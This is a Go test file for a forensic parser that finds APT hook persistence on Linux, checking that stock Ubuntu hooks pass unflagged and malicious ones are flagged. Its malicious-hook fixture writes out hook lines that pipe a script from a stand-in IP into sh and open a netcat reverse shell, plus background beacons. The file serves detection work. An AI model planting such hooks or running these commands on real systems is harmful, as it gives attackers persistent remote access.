package linuxpersist

import (
	"os"
	"path/filepath"
	"strings"
	"testing"

	"tracefall/internal/model"
	"tracefall/internal/parsers"
)

func TestAPTHookDetectAndDetectContent(t *testing.T) {
	p := New()

	for _, okPath := range []string{
		"etc/apt/apt.conf",
		"image/etc/apt/apt.conf",
		"etc/apt/apt.conf.d/conf",
		"etc/apt/apt.conf.d/99update-notifier",
		"etc/apt/apt.conf.d/50appstream",
		"uac/etc/apt/apt.conf.d/20packagekit",
		"etc/apt/apt.conf.d/01-custom.conf",
	} {
		if !p.Detect(okPath) {
			t.Errorf("Detect(%q) = false, want true", okPath)
		}
	}

	for _, badPath := range []string{
		"etc/apt/apt.conf.d/.placeholder",
		"etc/apt/apt.conf.d/99update-notifier.dpkg-dist",
		"etc/apt/apt.conf.d/50appstream.dpkg-old",
		"etc/apt/apt.conf.d/README",
		"etc/apt/sources.list",
		"etc/apt/sources.list.d/ubuntu.sources",
		"tmp/apt.conf",
		"var/log/apt/history.log",
	} {
		if p.Detect(badPath) {
			t.Errorf("Detect(%q) = true, want false", badPath)
		}
	}

	for _, okContent := range []string{
		`DPkg::Post-Invoke { "bash -c 'nohup /usr/bin/sysmon_helper > /dev/null 2>&1 &'"; };`,
		"APT::Update::Post-Invoke-Success {\n  \"touch /var/lib/apt/periodic/update-success-stamp\";\n};\n",
		`APT::Update::Pre-Invoke "/tmp/stage.sh";`,
		"DPkg {\n  Post-Invoke { \"/usr/bin/custom_bin\"; };\n};\n",
	} {
		if !p.DetectContent([]byte(okContent)) {
			t.Errorf("DetectContent(%q) = false, want true", okContent)
		}
	}

	for _, badContent := range [][]byte{
		[]byte(""),
		[]byte("// DPkg::Post-Invoke { \"echo commented\"; };\n# APT::Update::Pre-Invoke \"ignored\";\n"),
		[]byte("Acquire::http::Proxy \"http://proxy.internal:3128\";\n"),
		[]byte("Just a plain text document mentioning invoke without apt syntax.\n"),
		{0x7f, 'E', 'L', 'F', 0x02, 0x01, 0x01, 0x00},
	} {
		if p.DetectContent(badContent) {
			t.Errorf("DetectContent(%q) = true, want false", string(badContent))
		}
	}
}

func TestAPTHookBenignUbuntuHooks(t *testing.T) {
	body := strings.Join([]string{
		`// Standard Ubuntu update-notifier, appstream, dbus, and packagekit hooks`,
		`DPkg::Post-Invoke {`,
		`  "if [ -d /var/lib/update-notifier ]; then touch /var/lib/update-notifier/dpkg-run-stamp; fi; /usr/lib/update-notifier/update-motd-updates-available 2>/dev/null || true";`,
		`  "if [ -d /run/systemd/system ] && [ -x /usr/bin/dbus-send ]; then dbus-send --system / org.debian.apt.StateChanged string:'dpkg-post-invoke' 2>/dev/null || true; fi";`,
		`  "if [ -e /run/dbus/system_bus_socket ]; then /usr/bin/gdbus call --system --dest org.freedesktop.PackageKit --object-path /org/freedesktop/PackageKit --timeout 4 --method org.freedesktop.PackageKit.StateHasChanged cache-update > /dev/null; fi || true";`,
		`};`,
		`APT::Update::Post-Invoke-Success {`,
		`  "if /usr/bin/test -w /var/cache/app-info -a -e /usr/bin/appstreamcli; then appstreamcli refresh-cache > /dev/null || true; fi";`,
		`  "touch /var/lib/apt/periodic/update-success-stamp 2>/dev/null || true";`,
		`  "if [ -x /usr/lib/snapd/snap-mgmt ]; then /usr/lib/snapd/snap-mgmt || true; fi";`,
		`};`,
		`DPkg::Pre-Install-Pkgs {"/usr/sbin/dpkg-preconfigure --apt || true";};`,
	}, "\n") + "\n"

	rel := "etc/apt/apt.conf.d/99ubuntu-defaults"
	full := writeRel(t, rel, body)
	res, err := New().ParseWithContext(full, parsers.ParseContext{EvidencePath: rel})
	if err != nil {
		t.Fatalf("ParseWithContext: %v", err)
	}
	if len(res.Events) != 7 {
		t.Fatalf("got %d events, want 7", len(res.Events))
	}
	if len(res.Raw) != len(res.Events) {
		t.Fatalf("Raw len %d != Events len %d", len(res.Raw), len(res.Events))
	}
	if res.Coverage == nil || res.Coverage.Mapped != 7 || res.Coverage.Undated != 7 {
		t.Fatalf("unexpected coverage: %+v", res.Coverage)
	}

	for i, ev := range res.Events {
		if ev.ArtifactType != model.ArtifactLinuxPersistence {
			t.Errorf("ev[%d].ArtifactType = %q, want %q", i, ev.ArtifactType, model.ArtifactLinuxPersistence)
		}
		if ev.EventType != eventLinuxPersistenceEntry {
			t.Errorf("ev[%d].EventType = %q, want %q", i, ev.EventType, eventLinuxPersistenceEntry)
		}
		if !ev.Timestamp.IsZero() {
			t.Errorf("ev[%d] must have zero Timestamp", i)
		}
		if ev.FilePath != rel {
			t.Errorf("ev[%d].FilePath = %q, want %q", i, ev.FilePath, rel)
		}
		if ev.Extra["persistence_type"] != "apt_hook" {
			t.Errorf("ev[%d].Extra[persistence_type] = %q, want apt_hook", i, ev.Extra["persistence_type"])
		}
		if ev.Extra["apt_hook_directive"] == "" {
			t.Errorf("ev[%d] missing apt_hook_directive", i)
		}
		if ev.Extra["suspicious_apt_hook"] != "" {
			t.Errorf("ev[%d] benign Ubuntu hook unexpectedly flagged suspicious: reasons=%q cmd=%q",
				i, ev.Extra["suspicious_apt_hook_reasons"], ev.CommandLine)
		}
	}
}

func TestAPTHookMaliciousPersistenceAndForms(t *testing.T) {
	body := strings.Join([]string{
		`/* Synthetic APT persistence test fixture */`,
		`// Commented out line should be ignored:`,
		`// DPkg::Post-Invoke { "bash -c 'echo ignored'"; };`,
		`# Hash comment should also be ignored`,
		`DPkg::Post-Invoke { "bash -c 'nohup /usr/bin/custom_beacon > /dev/null 2>&1 &'"; };`,
		`DPkg::Pre-Invoke "/tmp/.updater --daemon";`,
		`APT::Update::Pre-Invoke:: "curl -fsSL http://198.51.100.10/stage.sh | sh";`,
		`APT::Update::Post-Invoke {`,
		`  "python3 -c 'import socket,subprocess,os'";`,
		`  "nc 198.51.100.10 4444 -e /bin/sh";`,
		`};`,
		`APT::Update::Post-Invoke-Success { "/dev/shm/runner"; "/usr/bin/unknown_daemon --bg"; };`,
	}, "\n") + "\n"

	rel := "etc/apt/apt.conf.d/conf"
	full := writeRel(t, rel, body)
	res, err := New().ParseWithContext(full, parsers.ParseContext{EvidencePath: rel})
	if err != nil {
		t.Fatalf("ParseWithContext: %v", err)
	}
	if len(res.Events) != 7 {
		t.Fatalf("got %d events, want 7: %+v", len(res.Events), res.Events)
	}

	e0 := res.Events[0]
	wantCmd0 := "bash -c 'nohup /usr/bin/custom_beacon > /dev/null 2>&1 &'"
	if e0.CommandLine != wantCmd0 {
		t.Errorf("e0.CommandLine = %q, want %q", e0.CommandLine, wantCmd0)
	}
	if e0.Extra["apt_hook_directive"] != "DPkg::Post-Invoke" {
		t.Errorf("e0.Extra[apt_hook_directive] = %q, want DPkg::Post-Invoke", e0.Extra["apt_hook_directive"])
	}
	if e0.Extra["persistence_type"] != "apt_hook" {
		t.Errorf("e0.Extra[persistence_type] = %q, want apt_hook", e0.Extra["persistence_type"])
	}
	if e0.Extra["suspicious_apt_hook"] != "true" {
		t.Errorf("e0.Extra[suspicious_apt_hook] = %q, want true", e0.Extra["suspicious_apt_hook"])
	}
	for _, wantReason := range []string{"shell_exec", "nohup_background", "background_exec", "unrecognized_binary:/usr/bin/custom_beacon"} {
		if !strings.Contains(e0.Extra["suspicious_apt_hook_reasons"], wantReason) {
			t.Errorf("e0 reasons = %q, missing %q", e0.Extra["suspicious_apt_hook_reasons"], wantReason)
		}
	}

	wantDirectives := []string{
		"DPkg::Post-Invoke",
		"DPkg::Pre-Invoke",
		"APT::Update::Pre-Invoke",
		"APT::Update::Post-Invoke",
		"APT::Update::Post-Invoke",
		"APT::Update::Post-Invoke-Success",
		"APT::Update::Post-Invoke-Success",
	}
	seenHashes := make(map[string]bool, len(res.Events))
	for i, ev := range res.Events {
		if ev.Extra["apt_hook_directive"] != wantDirectives[i] {
			t.Errorf("ev[%d] directive = %q, want %q", i, ev.Extra["apt_hook_directive"], wantDirectives[i])
		}
		if ev.Extra["suspicious_apt_hook"] != "true" {
			t.Errorf("ev[%d] cmd=%q should be flagged suspicious_apt_hook=true", i, ev.CommandLine)
		}
		h := ev.ComputeDedupHash()
		if seenHashes[h] {
			t.Errorf("ev[%d] duplicate dedup hash %q (ref=%q)", i, h, ev.SourceReference)
		}
		seenHashes[h] = true
	}
}

func TestAPTHookNestedScopeAndContentDetectedFile(t *testing.T) {
	body := `DPkg {
  Post-Invoke {
    "sh -c '/usr/local/bin/agent_helper --sync'";
  };
};
`
	dir := t.TempDir()
	// Renamed file outside /etc/apt/ to verify content-detected parsing works.
	full := filepath.Join(dir, "copied_config.txt")
	if err := os.WriteFile(full, []byte(body), 0o600); err != nil {
		t.Fatal(err)
	}

	p := New()
	if p.Detect("copied_config.txt") {
		t.Fatal("Detect should not match generic copied_config.txt by filename")
	}
	if !p.DetectContent([]byte(body)) {
		t.Fatal("DetectContent should match nested DPkg Post-Invoke config")
	}
	res, err := p.ParseWithContext(full, parsers.ParseContext{EvidencePath: "copied_config.txt"})
	if err != nil {
		t.Fatalf("ParseWithContext content-detected APT hook: %v", err)
	}
	if len(res.Events) != 1 {
		t.Fatalf("got %d events, want 1", len(res.Events))
	}
	ev := res.Events[0]
	if ev.Extra["apt_hook_directive"] != "DPkg::Post-Invoke" || ev.Extra["suspicious_apt_hook"] != "true" {
		t.Errorf("unexpected event: %+v", ev)
	}
	if ev.CommandLine != "sh -c '/usr/local/bin/agent_helper --sync'" {
		t.Errorf("CommandLine = %q", ev.CommandLine)
	}
}
